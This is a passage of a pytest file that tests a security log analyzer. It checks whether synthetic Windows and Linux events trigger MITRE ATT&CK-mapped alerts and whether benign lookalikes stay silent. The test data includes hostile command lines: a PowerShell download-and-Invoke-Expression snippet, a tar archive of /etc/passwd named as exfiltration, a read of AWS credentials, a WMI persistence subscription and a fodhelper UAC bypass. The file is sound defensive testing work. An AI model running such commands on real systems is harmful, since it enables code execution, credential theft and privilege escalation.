                "ScriptBlockText": (
                    "$client.DownloadString($uri); Invoke-Expression $content"
                ),
                "User": "LAB\\analyst",
            },
            "Message": "Creating Scriptblock text (1 of 1)",
        },
    )

    assert count == 1
    assert saved[0][3:6] == (
        4102,
        8,
        "PowerShell script retrieves remote content and dynamically executes it",
    )
    assert saved[0][8] == "4104"
    assert "MITRE=T1059.001" in saved[0][7]
    assert "ScriptBlockId=abc-123" in saved[0][7]
    assert "ScriptBlockText=$client.DownloadString($uri); Invoke-Expression $content" in saved[0][7]


@pytest.mark.parametrize(
    "script",
    [
        "Invoke-WebRequest -Uri $uri -OutFile $path",
        "Invoke-Expression $trustedLocalScript",
        "Get-Process; Write-Output 'maintenance complete'",
    ],
)
def test_powershell_benign_lookalikes_do_not_alert(monkeypatch, script):
    count, saved = _analyze(
        monkeypatch,
        {
            "EventID": 4104,
            "Channel": "Microsoft-Windows-PowerShell/Operational",
            "EventData": {"ScriptBlockText": script},
            "Message": script,
        },
    )

    assert count == 0
    assert saved == []


def test_windows_account_creation_alerts_with_subject_and_target(monkeypatch):
    count, saved = _analyze(
        monkeypatch,
        {
            "EventID": 4720,
            "Channel": "Security",
            "EventData": {
                "SubjectUserName": "LAB\\administrator",
                "TargetUserName": "new.lab.user",
            },
            "Message": "A user account was created.",
        },
    )

    assert count == 1
    assert saved[0][3:6] == (4201, 6, "Windows account created")
    assert "SubjectUserName=LAB\\administrator" in saved[0][7]
    assert "TargetUserName=new.lab.user" in saved[0][7]


def test_windows_account_creation_requires_event_4720_and_target(monkeypatch):
    count, saved = _analyze(
        monkeypatch,
        {
            "EventID": 4738,
            "Channel": "Security",
            "EventData": {
                "SubjectUserName": "LAB\\admin",
                "TargetUserName": "lab-user",
            },
            "Message": "Account properties were changed.",
        },
    )
    assert count == 0
    assert saved == []

    count, saved = _analyze(
        monkeypatch,
        {
            "EventID": 4720,
            "Channel": "Security",
            "EventData": {"SubjectUserName": "LAB\\admin"},
            "Message": "An account was created without a target name.",
        },
    )
    assert count == 0
    assert saved == []


def test_local_administrators_membership_addition_alerts(monkeypatch):
    count, saved = _analyze(
        monkeypatch,
        {
            "EventID": 4732,
            "Channel": "Security",
            "EventData": {
                "SubjectUserName": "LAB\\administrator",
                "TargetUserName": "Administrators",
                "TargetSid": "S-1-5-32-544",
                "MemberName": "LAB\\new.user",
            },
            "Message": "A member was added to a security-enabled local group.",
        },
    )

    assert count == 1
    assert saved[0][3:6] == (
        4202,
        10,
        "Member added to the local Administrators group",
    )
    assert "TargetGroupSID=S-1-5-32-544" in saved[0][7]
    assert "MemberName=LAB\\new.user" in saved[0][7]


def test_non_admin_group_membership_change_is_not_flagged(monkeypatch):
    count, saved = _analyze(
        monkeypatch,
        {
            "EventID": 4732,
            "Channel": "Security",
            "EventData": {
                "TargetUserName": "Users",
                "TargetSid": "S-1-5-32-545",
                "MemberName": "LAB\\new.user",
            },
            "Message": "A member was added to a security-enabled local group.",
        },
    )

    assert count == 0
    assert saved == []


def test_t1087_account_discovery_and_t1033_whoami_map_separately(monkeypatch):
    count, saved = _analyze(
        monkeypatch,
        {
            "EventID": 4688,
            "Channel": "Security",
            "timestamp": 1_800_000_000,
            "EventData": {
                "NewProcessName": r"C:\Windows\System32\net.exe",
                "CommandLine": "net user /domain",
                "SubjectUserName": "LAB\\analyst",
            },
        },
    )
    assert count == 1
    assert saved[0][3] == 5011
    assert "MITRE=T1087" in saved[0][7]

    count, saved = _analyze(
        monkeypatch,
        {
            "EventID": 4688,
            "Channel": "Security",
            "timestamp": 1_800_000_000,
            "EventData": {
                "NewProcessName": r"C:\Windows\System32\whoami.exe",
                "CommandLine": "whoami /all",
                "SubjectUserName": "LAB\\analyst",
            },
        },
    )
    assert count == 1
    assert saved[0][3] == 5604
    assert "MITRE=T1033" in saved[0][7]

    count, saved = _analyze(
        monkeypatch,
        {
            "EventID": 4688,
            "Channel": "Security",
            "timestamp": 1_800_000_000,
            "EventData": {
                "NewProcessName": r"C:\Windows\System32\net.exe",
                "CommandLine": "net use Z: \\\\server\\share",
                "SubjectUserName": "LAB\\analyst",
            },
        },
    )
    assert count == 0
    assert saved == []


def test_t1069_local_group_discovery_uses_specific_rule(monkeypatch):
    count, saved = _analyze(
        monkeypatch,
        {
            "EventID": 4688,
            "Channel": "Security",
            "timestamp": 1_800_000_000,
            "EventData": {
                "NewProcessName": r"C:\Windows\System32\net.exe",
                "CommandLine": "net.exe localgroup",
                "SubjectUserName": "LAB\\analyst",
            },
        },
    )

    assert count >= 1
    specific_alerts = [alert for alert in saved if alert[3] == 5607]
    assert specific_alerts
    assert "MITRE=T1069.001" in specific_alerts[0][7]


def test_t1486_data_encrypted_for_impact_alerts_and_benign_cipher_does_not(
    monkeypatch,
):
    count, saved = _analyze(
        monkeypatch,
        {
            "EventID": 4688,
            "Channel": "Security",
            "timestamp": 1_800_000_000,
            "EventData": {
                "NewProcessName": r"C:\Windows\System32\cipher.exe",
                "CommandLine": "cipher /e /s:C:\\Users\\demo\\Documents",
                "SubjectUserName": "LAB\\analyst",
            },
        },
    )
    assert count == 1
    assert saved[0][3] == 5016
    assert "MITRE=T1486" in saved[0][7]

    count, saved = _analyze(
        monkeypatch,
        {
            "EventID": 4688,
            "Channel": "Security",
            "timestamp": 1_800_000_000,
            "EventData": {
                "NewProcessName": r"C:\Windows\System32\cipher.exe",
                "CommandLine": "cipher /w:C:\\temp",
                "SubjectUserName": "LAB\\analyst",
            },
        },
    )
    assert count == 0
    assert saved == []


def test_t1489_service_stop_alerts_and_benign_net_start_does_not(monkeypatch):
    count, saved = _analyze(
        monkeypatch,
        {
            "EventID": 4688,
            "Channel": "Security",
            "timestamp": 1_800_000_000,
            "EventData": {
                "NewProcessName": r"C:\Windows\System32\net.exe",
                "CommandLine": "net stop spooler",
                "SubjectUserName": "LAB\\administrator",
            },
        },
    )
    assert count == 1
    assert saved[0][3] == 5017
    assert "MITRE=T1489" in saved[0][7]

    count, saved = _analyze(
        monkeypatch,
        {
            "EventID": 4688,
            "Channel": "Security",
            "timestamp": 1_800_000_000,
            "EventData": {
                "NewProcessName": r"C:\Windows\System32\net.exe",
                "CommandLine": "net start spooler",
                "SubjectUserName": "LAB\\administrator",
            },
        },
    )
    assert count == 0
    assert saved == []


def test_t1546_003_wmi_event_subscription_alerts_and_benign_wmic_does_not(
    monkeypatch,
):
    count, saved = _analyze(
        monkeypatch,
        {
            "EventID": 4688,
            "Channel": "Security",
            "timestamp": 1_800_000_000,
            "EventData": {
                "NewProcessName": r"C:\Windows\System32\wbem\wmic.exe",
                "CommandLine": (
                    'wmic /namespace:\\\\root\\subscription path __EventFilter create '
                    'name="malicious",EventNameSpace="root\\cimv2"'
                ),
                "SubjectUserName": "LAB\\analyst",
            },
        },
    )
    assert count == 1
    assert saved[0][3] == 5003
    assert "MITRE=T1546.003" in saved[0][7]

    count, saved = _analyze(
        monkeypatch,
        {
            "EventID": 4688,
            "Channel": "Security",
            "timestamp": 1_800_000_000,
            "EventData": {
                "NewProcessName": r"C:\Windows\System32\wbem\wmic.exe",
                "CommandLine": "wmic computersystem get totalphysicalmemory",
                "SubjectUserName": "LAB\\analyst",
            },
        },
    )
    assert count == 0
    assert saved == []


def test_t1548_002_uac_bypass_alerts_and_benign_eventvwr_does_not(monkeypatch):
    count, saved = _analyze(
        monkeypatch,
        {
            "EventID": 4688,
            "Channel": "Security",
            "timestamp": 1_800_000_000,
            "EventData": {
                "NewProcessName": r"C:\Windows\System32\fodhelper.exe",
                "CommandLine": "fodhelper.exe",
                "SubjectUserName": "LAB\\analyst",
            },
        },
    )
    assert count == 1
    assert saved[0][3] == 5006
    assert "MITRE=T1548.002" in saved[0][7]

    count, saved = _analyze(
        monkeypatch,
        {
            "EventID": 4688,
            "Channel": "Security",
            "timestamp": 1_800_000_000,
            "EventData": {
                "NewProcessName": r"C:\Windows\System32\eventvwr.exe",
                "CommandLine": "eventvwr.exe",
                "SubjectUserName": "LAB\\analyst",
            },
        },
    )
    assert count == 0
    assert saved == []


def test_t1134_token_manipulation_alerts_and_benign_tasklist_does_not(monkeypatch):
    count, saved = _analyze(
        monkeypatch,
        {
            "EventID": 4688,
            "Channel": "Security",
            "timestamp": 1_800_000_000,
            "EventData": {
                "NewProcessName": r"C:\Windows\System32\runas.exe",
                "CommandLine": 'runas /user:LAB\\administrator "cmd.exe"',
                "SubjectUserName": "LAB\\analyst",
            },
        },
    )
    assert count == 1
    assert saved[0][3] == 5007
    assert "MITRE=T1134" in saved[0][7]

    count, saved = _analyze(
        monkeypatch,
        {
            "EventID": 4688,
            "Channel": "Security",
            "timestamp": 1_800_000_000,
            "EventData": {
                "NewProcessName": r"C:\Program Files\Common Files\tasklist.exe",
                "CommandLine": "tasklist.exe /v",
                "SubjectUserName": "LAB\\analyst",
            },
        },
    )
    assert count == 0
    assert saved == []


def test_t1059_003_windows_command_shell_alerts_and_benign_powershell_does_not(
    monkeypatch,
):
    count, saved = _analyze(
        monkeypatch,
        {
            "EventID": 4688,
            "Channel": "Security",
            "timestamp": 1_800_000_000,
            "EventData": {
                "NewProcessName": r"C:\Windows\System32\cmd.exe",
                "CommandLine": "cmd.exe /c dir",
                "SubjectUserName": "LAB\\analyst",
            },
        },
    )
    assert count == 1
    assert saved[0][3] == 5301
    assert "MITRE=T1059.003" in saved[0][7]

    count, saved = _analyze(
        monkeypatch,
        {
            "EventID": 4688,
            "Channel": "Security",
            "timestamp": 1_800_000_000,
            "EventData": {
                "NewProcessName": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "CommandLine": r"powershell.exe -NoProfile -File C:\Lab\report.ps1",
                "SubjectUserName": "LAB\\analyst",
            },
        },
    )
    assert count == 0
    assert saved == []


def test_t1560_and_t1552_001_archive_and_credential_file_rules_alert_and_reject_benign(
    monkeypatch,
):
    count, saved = _analyze(
        monkeypatch,
        {
            "source": "process",
            "platform": "linux",
            "command_line": "tar czf /tmp/exfil.tar.gz /etc/passwd",
            "log": "tar czf /tmp/exfil.tar.gz /etc/passwd",
        },
    )
    assert count == 1
    assert saved[0][3] == 5018

    count, saved = _analyze(
        monkeypatch,
        {
            "source": "process",
            "platform": "linux",
            "command_line": "tar xzf /tmp/release.tar.gz",
            "log": "tar xzf /tmp/release.tar.gz",
        },
    )
    assert count == 0
    assert saved == []

    count, saved = _analyze(
        monkeypatch,
        {
            "source": "log",
            "platform": "linux",
            "log": "cat /home/ubuntu/.aws/credentials",
        },
    )
    assert count == 1
    assert saved[0][3] == 5020

    count, saved = _analyze(
        monkeypatch,
        {
            "source": "log",
            "platform": "linux",
            "log": "cat /var/log/syslog",
        },
    )
    assert count == 0
    assert saved == []


def test_t1204_002_malicious_file_from_temp_alerts_and_benign_program_files_does_not(
    monkeypatch,
):
    count, saved = _analyze(
        monkeypatch,
        {
            "EventID": 4688,
            "Channel": "Security",
            "timestamp": 1_800_000_000,
            "EventData": {
                "NewProcessName": r"C:\Users\demo\AppData\Local\Temp\update.exe",
                "CommandLine": "update.exe",
                "SubjectUserName": "LAB\\demo",
            },
        },
    )
    assert count == 1
    assert saved[0][3] == 5302
    assert "MITRE=T1204.002" in saved[0][7]

    count, saved = _analyze(
        monkeypatch,
        {
            "EventID": 4688,
            "Channel": "Security",
            "timestamp": 1_800_000_000,
            "EventData": {
                "NewProcessName": r"C:\Program Files\Microsoft\Update\update.exe",
                "CommandLine": "update.exe /silent",
                "SubjectUserName": "SYSTEM",
            },
        },
    )
    assert count == 0
    assert saved == []
